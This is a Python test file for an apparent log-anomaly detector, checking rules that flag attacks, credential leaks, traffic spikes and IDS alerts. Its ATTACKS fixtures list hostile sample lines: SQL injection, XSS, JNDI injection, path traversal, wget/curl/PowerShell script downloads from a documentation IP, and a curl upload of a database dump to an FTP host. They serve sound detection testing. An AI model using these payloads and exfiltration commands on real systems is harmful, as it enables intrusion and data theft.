"""Stage 11 (E1-E9): the entity mapper's anomalies. Invented fixtures only (documentation addresses)."""
import json
import re
import shutil
import sqlite3
import sys
import tempfile
import time
import unittest
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

from test_mapper_stream import stream_copy  # noqa: E402

from voyager.analyzers.anomalies import detect, report, rules  # noqa: E402

IP, DST, EXT = "203.0.113.7", "198.51.100.20", "203.0.113.9"
H0 = int(datetime(2026, 10, 20, tzinfo=timezone.utc).timestamp())


def iso(h, m=0):
    return datetime.fromtimestamp(H0 + h * 3600 + m * 60, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000+00:00")


ATTACKS = {
    "web.sqli": ["GET /item.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1",
                 "GET /p?id=1' AND SLEEP(5)-- HTTP/1.1"],
    "web.cmd": [f"GET /cgi-bin/x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1", "proc=cmd.exe /c whoami"],
    # Z2: a downloader fetching a script or program, as a host logs the command (not chained in a request)
    "exec.download": [f"sudo: jdoe : TTY=pts/0 ; COMMAND=/usr/bin/curl -s http://{EXT}/x0.sh",
                      f"cmd=wget -q -O /tmp/a https://{EXT}/a.elf", f"wget http://{EXT}/tools/s.py -O /tmp/s.py",
                      f"powershell iwr http://{EXT}/p.ps1 -OutFile p.ps1"],
    "web.traversal": ["GET /download?file=../../../../etc/passwd HTTP/1.1",
                      "GET /view?file=c:\\windows\\system32\\drivers\\etc\\hosts HTTP/1.1",
                      "GET /c:/windows/system32/cmd.exe HTTP/1.1"],
    "web.xss": ["GET /search?q=<script>alert(1)</script> HTTP/1.1"],
    "web.injection": [f"ua=\"${{jndi:ldap://{EXT}/a}}\"", "GET /page?name={{7*7}} HTTP/1.1"],
    "web.shell": ["POST /uploads/x.php?cmd=id HTTP/1.1"],
    "leak.key": ["-----BEGIN RSA PRIVATE KEY----- MIIEow"],
    "leak.secret": ["config db_password=S3cretValue1 loaded", "key AKIAABCDEFGHIJKLMNOP used",
                    # field digest v9, 2026-12-10: an account's password given to curl on its command line
                    "curl -s --ntlm -u CORP\\jdoe:Winter2026@x https://intranet.example.org/",
                    "curl --user=jdoe:S3cretPass1 https://example.org/"],
    "leak.tool": ["mysqldump -u root --all-databases > /tmp/a.sql", "tar czf /tmp/www.tgz /var/www",
                  f"curl -T /tmp/a.sql ftp://{EXT}/"],
}
BENIGN = ["GET /union-station/select.html HTTP/1.1", f"sshd: Failed password for jdoe from {IP} port 22",
          "user login password=****** ok", "password= empty", "select count(*) from users",
          "GET /img/../logo.png HTTP/1.1", "the script ran at noon", "onboarding=1 step=2",
          "GET /docs/tar-guide.html HTTP/1.1", "secret=REDACTED",
          "docker run -u 1000:1000 img", "curl -s https://example.org/a; ls -T /tmp",
          "curl -s https://example.org/status.json", "wget https://example.org/docs/install.html",
          # a JSON body's line breaks are the two characters \n (field digest v12: code naming curl, then -T)
          '{"content": "for t in (\'curl\', \'gzip\'):\\n    print(t)\\nrun(\'tar -T list\')"}',
"curl -u jdoe:**** https://example.org/", "sort -u /tmp/a.txt",
          # a Windows event naming a System32 process is not a request for it (field digest, 2026-12-10)
          "An account was logged on. ProcessName='C:\\Windows\\System32\\lsass.exe' IpAddress=-",
          "Process Name:\tC:\\Windows\\System32\\services.exe"]

EVE = json.dumps({"timestamp": "2026-10-21T17:00:00.000000+0000", "event_type": "alert", "src_ip": IP,
                  "src_port": 51515, "dest_ip": DST, "dest_port": 80, "proto": "TCP",
                  "alert": {"signature_id": 2006446, "signature": "ET WEB_SERVER SQL Injection Attempt",
                            "category": "Web Application Attack", "severity": 1}})
FAST = (f"10/21/2026-17:02:00.000000  [**] [1:2010935:3] ET SCAN Suspicious inbound [**] "
        f"[Classification: Potentially Bad Traffic] [Priority: 2] {{TCP}} {IP}:4444 -> {DST}:1433")


class RulesTest(unittest.TestCase):
    def test_each_rule_has_its_fixture(self):
        for rid, raws in ATTACKS.items():
            for raw in raws:
                with self.subTest(rid=rid, raw=raw):
                    self.assertIn(rid, rules.match(raw))

    def test_encoded_rule_inputs_match_once_and_keep_original_evidence(self):
        from base64 import b64encode
        from urllib.parse import quote

        from voyager.analyzers import incident
        from voyager.analyzers.anomalies import Anomalies

        plain = "mysqldump"
        nested = quote("".join(f"%{ord(c):02X}" for c in plain), safe="")
        packet = "base64:" + b64encode(plain.encode()).decode()
        for raw in (nested, "&#109;ysqldump", packet, f"{plain} details={packet}"):
            with self.subTest(raw=raw):
                self.assertEqual(rules.match(raw), ["leak.tool"])
                self.assertEqual(rules.scan(raw)[0], ["leak.tool"])
        ps_packet = "powershell.exe -enc " + b64encode(plain.encode("utf-16le")).decode()
        self.assertIn("leak.tool", rules.match(ps_packet))
        blob = b64encode(plain.encode()).decode()
        assigned = f"$body = '{blob}'; [Convert]::FromBase64String($body)"
        self.assertEqual(rules.match(assigned), ["leak.tool"])
        self.assertNotIn(blob, rules.display_text(assigned))
        finding_raw = b'{"class_uid":2004,"severity_id":4,"finding_info":{"title":"Synthetic"},"operation":"detect"}'
        finding = b64encode(finding_raw).decode()
        self.assertIn("ocsf.finding", rules.scan(finding_raw.decode())[0])
        self.assertIn("ocsf.finding", rules.scan("base64:" + finding)[0])
        self.assertNotIn("ocsf.finding", rules.scan("payload=base64:" + finding)[0])
        self.assertEqual(rules.match("base64:not;a;packet"), [])
        oversized = "base64:" + "A" * 400_000 + " " + packet
        self.assertEqual(rules.match(oversized), [])
        self.assertNotIn(packet, rules.display_text(oversized))
        with sqlite3.connect(":memory:") as con:
            analyzer = Anomalies()
            analyzer.open(con)
            analyzer.begin(con, "pull")
            self.assertTrue(analyzer.ingest(con, "pull", {"_raw": packet, "_time": H0}))
            analyzer.commit(con, "pull")
            self.assertEqual(con.execute("SELECT raw, rules FROM anom_hit").fetchall(), [(packet, "leak.tool")])
        self.assertEqual(incident.isolate(packet, "leak.tool")[0], plain)
        request = f"GET /ops?name={nested} HTTP/1.1"
        self.assertEqual(incident.isolate(request, "leak.tool"), (plain, "in parameter name of /ops"))

        # A decoded credential finding must not drop a different credential already visible in the same event.
        secret = b64encode(b"password=synthetic-secret").decode()
        raw = f"Bearer SyntheticTokenForTest base64:{secret}"
        res = {"hits": [{"raw": raw, "t": H0, "host": IP}], "findings": [
            {"rule": "leak.secret", "cat": "leak", "sev": "medium", "title": "Credential in clear",
             "source": "corp", "t0": H0, "t1": H0, "count": 1, "hits": [0]}]}
        model = incident.build(res, set())
        self.assertEqual({c["value"] for c in model["creds"]}, {"synthetic-secret", "SyntheticTokenForTest"})

    @staticmethod
    def _credential_model(raw):
        from voyager.analyzers import incident

        return incident.build({"hits": [{"raw": raw, "t": H0, "host": IP}], "findings": [
            {"rule": "leak.secret", "cat": "leak", "sev": "medium", "title": "Credential in clear",
             "source": "corp", "t0": H0, "t1": H0, "count": 1, "hits": [0]}]}, set())

    def test_request_parameter_is_masked_in_key_context(self):
        from voyager.analyzers import incident

        for key in ("password", "%2570assword"):
            with self.subTest(key=key):
                raw = f"GET /ops?{key}=synthetic-alpha HTTP/1.1"
                self.assertEqual(incident.isolate(raw, "leak.secret"), ("****", "in parameter password of /ops"))
                model = self._credential_model(raw)
                self.assertNotIn("synthetic-alpha", model["steps"][0]["events"][0][2])
                self.assertEqual([c["value"] for c in model["creds"]], ["synthetic-alpha"])
        raw = "GET /ops?other=one&item=&#109;ysqldump&last=two HTTP/1.1"
        self.assertEqual(incident.isolate(raw, "leak.tool"), ("mysqldump", "in parameter item of /ops"))

    def test_all_distinct_decoded_credentials_belong_to_one_hit(self):
        from base64 import b64encode

        alpha, beta = "synthetic-alpha", "synthetic-beta"

        def wrap(v):
            return "base64:" + b64encode(f"password={v}".encode()).decode()

        for raw, values in ((f"password={alpha} {wrap(beta)}", {alpha, beta}),
                            (f"{wrap(alpha)} {wrap(beta)}", {alpha, beta}),
                            (f"password={alpha} {wrap(alpha)}", {alpha})):
            with self.subTest(raw=raw):
                self.assertEqual(rules.match(raw), ["leak.secret"])
                model = self._credential_model(raw)
                self.assertEqual({(c["value"], c["events"]) for c in model["creds"]}, {(v, 1) for v in values})

    def test_encoded_sensitive_fields_keep_one_final_value_and_mask_full_span(self):
        from base64 import b64encode

        from voyager.analyzers import incident

        value = "synthetic-alpha"
        blob = b64encode(value.encode()).decode()
        for field in ("password%253Dsynthetic-alpha", "password=synthetic&#45;alpha",
                      "password=synthetic%252Dalpha", "password=base64:" + blob,
                      "password=data:text/plain;charset=utf-8;base64," + blob):
            with self.subTest(field=field):
                raw = f"GET /ops?{field} HTTP/1.1"
                self.assertEqual(incident.isolate(raw, "leak.secret"), ("****", "in parameter password of /ops"))
                model = self._credential_model(raw)
                self.assertEqual([(c["value"], c["events"]) for c in model["creds"]], [(value, 1)])
                self.assertEqual(model["steps"][0]["events"][0][2], "GET /ops?password=**** HTTP/1.1")
        raw = "password=synthetic%252Dalpha"
        self.assertEqual([c["value"] for c in self._credential_model(raw)["creds"]], [value])

    def test_named_and_wrapped_unnamed_credential_share_one_hit(self):
        from base64 import b64encode

        blob = b64encode(b"password=synthetic-alpha").decode()
        model = self._credential_model(f"user=alex password=synthetic-alpha base64:{blob}")
        self.assertEqual([(c["account"], c["value"], c["events"]) for c in model["creds"]],
                         [("alex", "synthetic-alpha", 1)])

    def test_encoded_ids_requires_a_whole_record(self):
        from urllib.parse import quote

        self.assertIsNotNone(rules.ids_alert(quote(EVE, safe="")))
        self.assertIsNotNone(rules.ids_alert("2026-10-21T17:00:00Z sensor.example EVE: " + EVE))
        for raw in ("%78%3D" + quote(EVE, safe=""), "%47ET%20/info?item=" + quote(EVE, safe="")):
            with self.subTest(raw=raw):
                self.assertIsNone(rules.ids_alert(raw))

    def test_routine_scan_does_not_enter_unneeded_decode_walks(self):
        from unittest.mock import patch

        from voyager.analyzers.anomalies import encoded

        for raw, walks in (("2026-10-21T17:00:00Z action=allow rule=proxy-out", 0),
                           ("GET /info?item=one&mode=two HTTP/1.1", 0),
                           ("GET /info?item=one%20two&mode=test HTTP/1.1", 1)):
            with self.subTest(raw=raw), patch.object(encoded, "_candidates", wraps=encoded._candidates) as decode:
                self.assertEqual(rules.scan(raw)[0], [])
                self.assertLessEqual(decode.call_count, walks)

    def test_a_download_chained_into_a_request_is_told_once(self):
        # Z2: the command injection already tells it; the same event is not a second, download step
        self.assertEqual(rules.match(f"GET /cgi-bin/x.cgi?q=a;wget%20http://{EXT}/x.sh HTTP/1.1"), ["web.cmd"])

    def test_benign_look_alikes_match_nothing(self):
        for raw in BENIGN:
            with self.subTest(raw=raw):
                self.assertEqual(rules.match(raw), [])

    def test_every_rule_states_its_criterion(self):
        for r in rules.RULES:
            self.assertTrue(r.criterion and r.title and r.cat in rules.CATS and r.sev in ("high", "medium", "low"))

    def test_ids_alerts(self):
        a = rules.ids_alert(EVE)
        self.assertEqual((a["signature"], a["src"], a["dst"], a["sev"]),
                         ("ET WEB_SERVER SQL Injection Attempt", IP, DST, "high"))
        f = rules.ids_alert(FAST)
        self.assertEqual((f["signature"], f["src"], f["dst"], f["sev"]), ("ET SCAN Suspicious inbound", IP, DST, "medium"))
        self.assertIsNone(rules.ids_alert(json.dumps({"event_type": "flow", "src_ip": IP})))
        self.assertIsNone(rules.ids_alert("GET /alert HTTP/1.1"))

    def test_bytes(self):
        self.assertEqual(rules.bytes_of(f'{IP} - - [21/Oct/2026:10:00:00 +0000] "GET /a HTTP/1.1" 200 5120 "-" "x"'), 5120)
        self.assertEqual(rules.bytes_of("action=allow bytes_out=777 bytes_in=10"), 787)
        self.assertEqual(rules.bytes_of("sc-bytes=12 cs-bytes=3"), 15)
        self.assertIsNone(rules.bytes_of("nothing here 200 300"))

    def test_cost_per_event(self):
        lines = ([f'{IP} - - [21/Oct/2026:10:00:{i % 60:02d} +0000] "GET /shop/item/{i}?ref=home HTTP/1.1" 200 {i} '
                  f'"https://www.example.com/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"' for i in range(2000)]
                 + [f"action=allow src={IP} dst={DST} dport=443 bytes_out={i} rule=web-out" for i in range(1000)]
                 + [f"GET /info?item=one{'%20two' if i % 2 else ''}&mode={i} HTTP/1.1" for i in range(1000)])
        best = None
        for _ in range(3):
            t = time.perf_counter()
            for raw in lines:
                rules.scan(raw)
            el = (time.perf_counter() - t) / len(lines) * 1e6
            best = el if best is None else min(best, el)
        self.assertLess(best, 25.0)


class CountWordsTest(unittest.TestCase):
    def test_one_reads_singular(self):
        # field digest v6: "busiest hour of its first day 1 events; 1 active hours"
        self.assertEqual(detect.count(1, "active hour"), "1 active hour")
        self.assertEqual(detect.count(1200, "event"), "1,200 events")


class SpikeTest(unittest.TestCase):
    def series(self, vals):
        return {H0 + i * 3600: v for i, v in enumerate(vals) if v}

    def test_one_burst_over_a_steady_series(self):
        vals = [5] * 48
        vals[30] = vals[31] = 80
        s = detect.spikes(self.series(vals))
        self.assertEqual(len(s), 1)
        self.assertEqual((s[0]["t0"], s[0]["t1"], s[0]["peak"], s[0]["total"], s[0]["median"]),
                         (H0 + 30 * 3600, H0 + 32 * 3600 - 1, 80, 160, 5))
        self.assertGreaterEqual(s[0]["z"], 5)

    def test_steady_short_and_sparse_series_give_none(self):
        self.assertEqual(detect.spikes(self.series([5] * 48)), [])
        short = [5] * 20
        short[10] = 90
        self.assertEqual(detect.spikes(self.series(short)), [])
        sparse = [0] * 48
        for i in (2, 20, 30):
            sparse[i] = 40
        self.assertEqual(detect.spikes(self.series(sparse)), [])

    def test_volume_needs_a_megabyte(self):
        vals = [100] * 48
        vals[40] = 900_000
        self.assertEqual(detect.spikes(self.series(vals), min_n=detect.MIN_BYTES), [])
        vals[40] = 5_000_000
        self.assertEqual(len(detect.spikes(self.series(vals), min_n=detect.MIN_BYTES)), 1)


def access(h, m, path, size=1000):
    return {"_time": iso(h, m), "host": "web-01", "sourcetype": "access", "index": "web",
            "_raw": f'{IP} - - [x] "GET {path} HTTP/1.1" 200 {size} "-" "agent"'}


def build_case(src):
    """One value (IP) searched alone: a steady web source with a burst hour, a firewall, a sparse source, an IDS
    source that starts late with a burst; raw pulls of the web and IDS sources."""
    src = Path(src)
    seeds = [{"value": IP, "slug": "01_ip", "earliest": "-7d", "latest": "now", "done": True}]
    src.mkdir(parents=True)
    (src / "case.json").write_text(json.dumps({"seeds": seeds}), encoding="utf-8")
    st1 = []
    for h in range(48):
        st1.append({"index": "web", "sourcetype": "access", "_time": iso(h), "count": "80" if h == 30 else "5"})
        st1.append({"index": "net", "sourcetype": "fw:traffic", "_time": iso(h), "count": "3"})
    for h in (2, 20, 30):
        st1.append({"index": "os", "sourcetype": "cron", "_time": iso(h), "count": "40"})
    for h in range(40, 48):
        st1.append({"index": "ids", "sourcetype": "suricata", "_time": iso(h), "count": "60" if h == 40 else "2"})
    d = src / "seeds" / "01_ip" / "stage1"
    d.mkdir(parents=True)
    (d / "part-0001.jsonl").write_text("".join(json.dumps(r) + "\n" for r in st1), encoding="utf-8")

    def pull(name, meta, rows):
        f = src / "seeds" / "01_ip" / "raw" / name
        f.mkdir(parents=True)
        (f / "node.json").write_text(json.dumps(meta), encoding="utf-8")
        (f / "part-0001.jsonl").write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")

    web = [access(h, 10, "/index.html", 50_000_000 if h == 44 else 1000) for h in range(48)]
    web.append(access(41, 5, "/item.php?id=1%27%20UNION%20SELECT%20password%20FROM%20users--"))
    web.append(access(12, 5, "/union-station/select.html"))
    pull("web__access", {"index": "web", "sourcetype": "access"}, web)
    ids = [{"_time": iso(41, 0), "host": "sensor-1", "sourcetype": "suricata", "index": "ids", "_raw": EVE}]
    pull("ids__suricata", {"index": "ids", "sourcetype": "suricata"}, ids)


class SourceChangeTest(unittest.TestCase):
    # owner, shapes #1, 2026-12-10, "New logs" and "Very active windows": besides sources seen for the first time,
    # a known source came back after days of silence, and a known source turned busy (events nearly every hour)
    # without any hour high enough to be a spike
    H = 3600

    def test_a_known_source_back_after_a_silence(self):
        s = {h * self.H: 2 for h in range(0, 100, 5)}           # every 5 hours, then silent until hour 300
        s.update({h * self.H: 3 for h in range(300, 311)})
        back = detect.back_after_silence(s, 24 * self.H)
        self.assertEqual((back["t0"], back["silent"], back["active"], back["count"]), (300 * self.H, 204, 11, 33))

    def test_a_regular_schedule_is_not_a_return(self):
        self.assertIsNone(detect.back_after_silence({h * self.H: 1 for h in range(0, 700, 168)}, 24 * self.H))
        self.assertIsNone(detect.back_after_silence({h * self.H: 1 for h in (0, 5, 10, 30)}, 24 * self.H))

    def test_a_known_source_turned_busy(self):
        s = {h * self.H: 1 for h in range(0, 200, 20)}          # one event every 20 hours, then every hour
        s.update({h * self.H: 4 for h in range(200, 300)})
        busy = detect.busy_window(s, 0, 300 * self.H - 1)
        self.assertEqual((busy["t0"], busy["t1"], busy["active"], busy["hours"], busy["out_active"],
                          busy["out_hours"]), (200 * self.H, 300 * self.H - 1, 100, 100, 10, 200))

    def test_always_busy_or_a_short_burst_is_no_busy_window(self):
        self.assertIsNone(detect.busy_window({h * self.H: 1 for h in range(300)}, 0, 300 * self.H - 1))
        s = {h * self.H: 1 for h in range(0, 300, 20)}
        s.update({h * self.H: 50 for h in range(100, 110)})    # ten hours: a spike's matter, not a busy window
        self.assertIsNone(detect.busy_window(s, 0, 300 * self.H - 1))


class CaseTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp()
        src = Path(cls.tmp) / "src"
        build_case(src)
        cls.ed = Path(cls.tmp) / "case"
        stream_copy(src, cls.ed)
        cls.res = detect.analyse(cls.ed)

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def find(self, cat, source=None):
        return [f for f in self.res["findings"] if f["cat"] == cat and (source is None or f["source"] == source)]

    def test_event_spike_with_its_criterion(self):
        sp = self.find("spike")
        self.assertEqual([(f["source"], f["t0"], f["value"]) for f in sp], [("web · access", H0 + 30 * 3600, IP)])
        self.assertIn("median", sp[0]["criterion"])

    def test_late_source_is_new_and_high(self):
        new = self.find("new")
        self.assertEqual([(f["source"], f["sev"], f["t0"]) for f in new], [("ids · suricata", "high", H0 + 40 * 3600)])
        # its active hours as a number too: the incident report tells a source that stayed busy (owner, shapes #1)
        self.assertEqual(f"{new[0]['active']} active hour", re.search(r"(\d+) active hour", new[0]["detail"]).group(0))

    def test_volume_spike(self):
        self.assertEqual([(f["source"], f["t0"]) for f in self.find("volume")], [("web · access", H0 + 44 * 3600)])
        # a flat byte series has a MAD of 0: its z-score is huge and is shown as a bound, not in exponent notation
        self.assertIn("z ≥ 1,000", self.find("volume")[0]["detail"])
        self.assertNotIn("e+", self.find("volume")[0]["detail"])

    def test_web_attack_hit_and_not_the_look_alike(self):
        web = self.find("web")
        self.assertEqual([(f["rule"], f["source"], f["count"]) for f in web], [("web.sqli", "web · access", 1)])
        raws = [self.res["hits"][i]["raw"] for i in web[0]["hits"]]
        self.assertTrue(all("UNION" in r for r in raws))

    def test_ids_alert_cross_checked(self):
        ids = self.find("ids")
        self.assertEqual(len(ids), 1)
        rel = {r["source"]: r["count"] for r in ids[0]["related"]}
        self.assertEqual(rel.get("web · access"), 2)           # 41:05 and 41:10, within 15 minutes of 41:00
        self.assertNotIn("ids · suricata", rel)
        self.assertTrue(any(o["rule"] == "web.sqli" for o in ids[0]["detections"]))

    def test_no_note_for_a_current_store(self):
        self.assertEqual(self.res["notes"], [])

    def test_the_detections_say_what_they_read(self):
        """The report's checks are told by the analysis that makes them: every timeline and every raw pull read."""
        cov = self.res["coverage"]["detections"]
        self.assertGreater(cov["eligible"], 0)
        self.assertEqual((cov["scanned"], cov["skipped"], cov["failed"]), (cov["eligible"], 0, 0))
        self.assertIn(cov["status"], ("complete", "verified_zero"))
        from voyager.analyzers import incident
        self.assertEqual(incident.prepare(self.ed)[0]["coverage"]["detections"], cov)

    def test_report_workbook_and_facts(self):
        out = Path(self.tmp) / "out"
        out.mkdir(exist_ok=True)
        summary = report.write_all(out, self.res, "Case: Anomalies")
        html = (out / "anomalies_report.html").read_text(encoding="utf-8")
        self.assertIn("UNION", html)
        self.assertIn("ET WEB_SERVER SQL Injection Attempt", html)
        self.assertTrue((out / "anomalies_events.xlsx").is_file())
        facts = json.loads((out / "anomalies_facts.json").read_text(encoding="utf-8"))
        self.assertEqual(facts["analyzer"], "anomalies")
        self.assertTrue(any(e["kind"] == "detection" for e in facts["entities"]))
        self.assertEqual(summary["findings"], len(self.res["findings"]))

    def test_kept_hits_are_judged_by_the_current_rules(self):
        """A rule fixed in a later release must reach investigations pulled before it: the rule ids stored at pull
        time are a pre-filter, the current rules decide (#153 kept 16,590 Windows events of a since-fixed rule)."""
        old = Path(self.tmp) / "stale"
        shutil.copytree(self.ed, old)
        con = sqlite3.connect(old / "mapper.db")
        con.execute("INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) SELECT randomblob(12), run, t, idx, st, "
                    "host, 'web.traversal', 'Process Name: C:\\Windows\\System32\\lsass.exe' FROM anom_hit LIMIT 1")
        con.execute("UPDATE anom_hit SET rules = 'web.retired' WHERE raw LIKE '%UNION%'")
        con.commit()
        con.close()
        res = detect.analyse(old)
        rule_ids = {f["rule"] for f in res["findings"] if f["cat"] == "web"}
        self.assertEqual(rule_ids, {"web.sqli"})

    def test_earlier_store_still_gives_timeline_anomalies(self):
        old = Path(self.tmp) / "old"
        shutil.copytree(self.ed, old)
        con = sqlite3.connect(old / "mapper.db")
        for t in ("anom_run", "anom_hit", "anom_vol"):
            con.execute(f"DROP TABLE {t}")
        con.commit()
        con.close()
        res = detect.analyse(old)
        cats = {f["cat"] for f in res["findings"]}
        self.assertTrue({"spike", "new"} <= cats)
        self.assertFalse(cats & {"web", "ids", "volume"})
        self.assertTrue(any("Release 9" in n for n in res["notes"]))
        cov = res["coverage"]["detections"]
        self.assertEqual(cov["status"], "incomplete")                # raw pulls not checked: no all-clear
        self.assertGreater(cov["skipped"], 0)


class GroupTest(unittest.TestCase):
    def test_a_finding_names_the_values_its_events_hold(self):
        """Values searched together or alone give the same findings: a pattern finding names the mapped values its
        events contain, not every value of the search that pulled them."""
        tmp = Path(tempfile.mkdtemp())
        try:
            src = tmp / "src"
            build_case(src)
            other = "cb.example.org"
            (src / "seeds" / "01_ip").rename(src / "g1")
            (src / "groups").mkdir()
            (src / "g1").rename(src / "groups" / "g1")
            seeds = [{"value": IP, "slug": "01_ip", "group": "g1", "earliest": "-7d", "latest": "now", "done": True},
                     {"value": other, "slug": "02_cb", "group": "g1", "earliest": "-7d", "latest": "now",
                      "done": True}]
            (src / "case.json").write_text(json.dumps({"seeds": seeds, "groups": {"g1": {"values": [IP, other]}}}),
                                           encoding="utf-8")
            stream_copy(src, tmp / "case")
            res = detect.analyse(tmp / "case")
            web = [f for f in res["findings"] if f["cat"] == "web"]
            self.assertTrue(web)
            self.assertEqual({f["value"] for f in web}, {IP})
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class NoCapTest(unittest.TestCase):
    def test_every_hit_reaches_the_report(self):
        hits = [{"t": H0 + i, "idx": "web", "st": "access", "host": "h", "run": "r", "rules": ["web.xss"],
                 "raw": f"GET /q?<script>{i}</script>"} for i in range(1200)]
        res = {"findings": [{"cat": "web", "sev": "medium", "rule": "web.xss", "title": "Script injection",
                             "criterion": "c", "source": "web · access", "idx": "web", "st": "access", "value": "",
                             "t0": H0, "t1": H0 + 1199, "count": 1200, "detail": "", "hits": list(range(1200)),
                             "related": [], "detections": []}],
               "hits": hits, "notes": [], "series": {}, "period": [H0, H0 + 1199]}
        with tempfile.TemporaryDirectory() as d:
            report.write_all(d, res, "t")
            html = (Path(d) / "anomalies_report.html").read_text(encoding="utf-8")
            self.assertIn("<script>1199</script>".replace("<", "\\u003c").replace(">", "\\u003e"), html)
            import zipfile
            with zipfile.ZipFile(Path(d) / "anomalies_events.xlsx") as z:
                events = z.read("xl/worksheets/sheet2.xml").decode("utf-8")
            self.assertEqual(events.count("<row "), 1201)          # the header and every event
            self.assertIn("1199", events)

    def test_report_timeline_draws_the_sources_hourly(self):
        t = (ROOT / "templates" / "reports" / "anomalies_report_template.html").read_text(encoding="utf-8")
        self.assertIn("D.series", t)                               # E7: the sources' hourly events, findings marked

    def test_issue_246_oversized_and_overflowing_byte_counts_keep_hits_without_overflow_error(self):
        from voyager import mapper_store
        from voyager.analyzers.anomalies import ANALYZER as anom

        with tempfile.TemporaryDirectory() as d:
            ed = Path(d) / "entities"
            ed.mkdir(parents=True)
            folder = ed / "seeds" / "01_k" / "raw" / "p1"
            folder.mkdir(parents=True)
            sink = mapper_store.RawSink(ed, folder, {"index": "main", "sourcetype": "corp:fw"})
            w = {"n": 1, "earliest": H0 - 60, "latest": H0 + 3600}
            big1 = (1 << 63) - 10
            rows = [
                # Unsigned 64-bit max sentinel + XSS hit in same pull
                {"_time": H0, "host": "fw01", "sourcetype": "corp:fw", "index": "main",
                 "_raw": "src=10.0.0.25 dst=198.51.100.91 dpt=443 proto=tcp action=alert bytes=18446744073709551615"},
                # Two valid 63-bit counters whose sum overflows signed 64-bit SQLite INTEGER
                {"_time": H0 + 1, "host": "fw01", "sourcetype": "corp:fw", "index": "main",
                 "_raw": f'GET /q?<script>1</script> bytes={big1}'},
                {"_time": H0 + 2, "host": "fw01", "sourcetype": "corp:fw", "index": "main",
                 "_raw": f'GET /q?<script>2</script> bytes={big1}'},
                # 4500-digit byte string must not raise ValueError on int()
                {"_time": H0 + 3, "host": "fw01", "sourcetype": "corp:fw", "index": "main",
                 "_raw": f'GET /q?<script>3</script> bytes={"9" * 4500}'},
            ]
            try:
                sink.begin(w)
                sink.rows(rows)
                sink.commit(w, len(rows))
            finally:
                sink.close()
            from contextlib import closing
            with closing(sqlite3.connect(ed / "mapper.db")) as con:
                hits = con.execute("SELECT COUNT(*) FROM anom_hit").fetchone()[0]
                vols = con.execute("SELECT COUNT(*) FROM anom_vol").fetchone()[0]
            self.assertGreaterEqual(hits, 3, "XSS hits in the same pull must be preserved")
            self.assertGreaterEqual(vols, 1, "volume rows must commit cleanly without OverflowError")
            self.assertIsNone(rules.bytes_of("bytes=18446744073709551615"))
            self.assertIsNone(rules.bytes_of(f"bytes={'9' * 4500}"))
            self.assertIsNotNone(anom)


if __name__ == "__main__":
    unittest.main()
